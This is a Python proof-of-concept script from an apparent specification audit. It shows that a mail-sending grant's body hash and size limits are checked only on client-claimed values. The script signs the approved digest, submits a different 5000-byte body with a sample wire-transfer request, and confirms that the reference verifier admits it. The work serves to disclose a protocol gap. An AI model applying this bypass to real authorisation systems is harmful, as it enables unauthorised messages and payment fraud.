#!/usr/bin/env python3
"""GRANTS-07 PoC: PROFILE-mail never requires the provider to bind the transmitted message to the signed
`mail/send` arguments (`body_sha256`, `size_bytes`).  The grant's `where.body_sha256` / `where.size_bytes`
predicates and the `seallink/bytes` reservation are therefore evaluated only on client-CLAIMED values; the
reference admission pipeline has no input through which the actual bytes could be checked for mail/send
(its `raw_message_bytes` parameter is consulted for `agent/guardian-message` only), and no vector covers it.

Contrast: for `mail/read` the profile spells out server-observed enforcement, and for
`agent/guardian-message` PROFILE-agent spells out `SHA256(raw_message_bytes) == arguments.message_sha256`.

Normative citations
-------------------
* profiles/PROFILE-mail-v1.md:80-83           mail/send where-table: `body_sha256` (eq/in, "pre-hashed digest"), `size_bytes` (range)
* profiles/PROFILE-mail-v1.md:85              server-side verification rule exists for mail/read ONLY
* profiles/PROFILE-mail-v1.md:86              mail/send: only the quota-reservation MUST
* profiles/PROFILE-agent-v1.md:95             guardian-message: "require raw message bytes ... SHA256(raw_message_bytes) == arguments.message_sha256"
* spec/SPEC-06-grants-and-delegation.md:65    "executor MUST derive effect parameters strictly from payload.arguments" (generic; no hash-binding rule)
* spec/SPEC-06-grants-and-delegation.md:169   Step 11e profile-specific checks enumerate mail/read and agent/guardian-message only
* tools/seallink_verifier.py:12524-12532      raw_message_bytes is used only when action == "agent/guardian-message"

Scenario: the issuer authorises exactly one pre-approved 10-byte notice
    where = {"body_sha256": {"eq": SHA256(approved)}, "size_bytes": {"range": ["0","64"]}}
The grantee signs arguments naming the approved digest/size and uploads a different 5000-byte body.
"""
from __future__ import annotations

import copy
import hashlib
import os
import re
import sys

sys.dont_write_bytecode = True


def _repo() -> str:
    if "--repo" in sys.argv:
        return sys.argv[sys.argv.index("--repo") + 1]
    p = os.path.dirname(os.path.abspath(__file__))
    while not os.path.exists(os.path.join(p, "tools", "seallink_verifier.py")):
        np = os.path.dirname(p)
        if np == p:
            raise SystemExit("repo root not found")
        p = np
    return p


REPO = _repo()
sys.path.insert(0, os.path.join(REPO, "tools"))
import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

G = rm.GENESIS_MAIN
_h32 = rm._h32
MB = "mailbox:id/alice:work"


def main() -> int:
    mail = open(os.path.join(REPO, "profiles", "PROFILE-mail-v1.md"), encoding="utf-8").read().split("\n")
    agent = open(os.path.join(REPO, "profiles", "PROFILE-agent-v1.md"), encoding="utf-8").read().split("\n")
    bind_re = re.compile(r"SHA256\([^)]*\)\s*==\s*`?arguments\.(body_sha256|message_sha256)")
    mail_lines = [i + 1 for i, ln in enumerate(mail) if "body_sha256" in ln]
    mail_bind = [i + 1 for i, ln in enumerate(mail) if bind_re.search(ln) or ("body_sha256" in ln and "MUST" in ln)]
    agent_bind = [i + 1 for i, ln in enumerate(agent) if bind_re.search(ln)]
    print(f"PROFILE-mail lines mentioning body_sha256: {mail_lines}; lines that bind it to the transmitted bytes with a MUST: {mail_bind or 'NONE'}")
    print(f"PROFILE-agent lines binding raw bytes to arguments.message_sha256: {agent_bind}")

    f = rm._base_invocation_fixture()
    k = f["_keys"]
    approved = b"OK to pay."  # 10 bytes
    evil = b"Please wire 10,000 EUR to IBAN XX00 ... " * 125  # 5000 bytes, different content
    h_ok = hashlib.sha256(approved).hexdigest()
    gp = copy.deepcopy(f["bundle"]["grants"][0]["payload"])
    gp["capabilities"] = [{
        "action": "mail/send", "target": MB,
        "where": {"body_sha256": {"eq": h_ok}, "size_bytes": {"range": ["0", "64"]}},
        "quotas": [
            {"kind": "seallink/count", "max": "1", "resource": MB, "unit": "messages", "window": "term"},
            {"kind": "seallink/bytes", "max": "64", "resource": MB, "unit": "bytes", "window": "term"},
        ],
    }]
    rm._reanchor_grant(f, gp)
    p = copy.deepcopy(f["invocation"]["payload"])
    p.update({"action": "mail/send", "arguments": {"to": "bob@example.org", "subject": "notice", "body_sha256": h_ok, "size_bytes": str(len(approved))}})
    inv = sl.sign_envelope(p, [k["agent_req"]["sk"]])
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=G, enforce_schemas=True, require_jsonschema=True)
    out = {}
    for label, raw in (("approved body (10 B)", approved), ("different 5000-byte body", evil)):
        j = sv.FencedJournal(_h32("poc7-" + label), chain_scope=("main", G))
        r = v.verify_invocation(inv, f["bundle"], sv.ChainView(f["chain"]), j, f["executor_cfg"], raw_message_bytes=raw)
        lines = [(l["quota_kind"], l["amount"]) for e in j.entries if e["kind"] == "reservation" for l in e["body"]["reservations"]]
        out[label] = (r.verdict, r.refusal_code)
        print(f"mail/send, signed body_sha256={h_ok[:16]}.. size_bytes=10, transmitted: {label:<26} sha256={hashlib.sha256(raw).hexdigest()[:16]}.. len={len(raw):>4} -> {r.verdict} {r.refusal_code} reserved={lines}")

    # control: the same reference DOES bind raw bytes for agent/guardian-message (see verifier 12531) - shown by source inspection
    src = open(os.path.join(REPO, "tools", "seallink_verifier.py"), encoding="utf-8").read()
    n_raw_uses = len(re.findall(r"raw_message_bytes is None or sl\.sha256\(raw_message_bytes\)", src))
    guarded = 'if action == "agent/guardian-message":' in src
    print(f"reference: raw_message_bytes hash check occurrences={n_raw_uses}, guarded by action == 'agent/guardian-message': {guarded}")

    vec = open(os.path.join(REPO, "vectors", "security-conformance.json"), encoding="utf-8").read()
    print(f"vectors: occurrences of 'body_sha256' inside a where-predicate context in security-conformance.json: {len(re.findall(r'\"where\": \\{[^}]*body_sha256', vec))}")

    ok = not mail_bind and bool(agent_bind) and all(vd == ("ADMIT", None) for vd in out.values()) and n_raw_uses == 1 and guarded
    if ok:
        print("CONFIRMED: a mail/send whose transmitted body differs from signed body_sha256/size_bytes is admitted; PROFILE-mail has no MUST binding them and no vector exists")
        return 0
    print("NOT REPRODUCED: " + repr((mail_bind, agent_bind, out, n_raw_uses, guarded)))
    return 1


if __name__ == "__main__":
    sys.exit(main())
